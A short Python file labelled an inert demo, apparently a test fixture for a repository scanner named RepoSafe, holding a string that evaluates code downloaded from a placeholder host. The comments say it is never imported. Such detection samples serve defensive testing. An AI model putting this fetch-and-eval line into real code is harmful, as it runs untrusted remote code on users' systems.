# INERT DEMO: strings that look like eval of downloaded content.
# This module is never imported by RepoSafe.
payload = "eval(requests.get('https://example.invalid/p').text)"
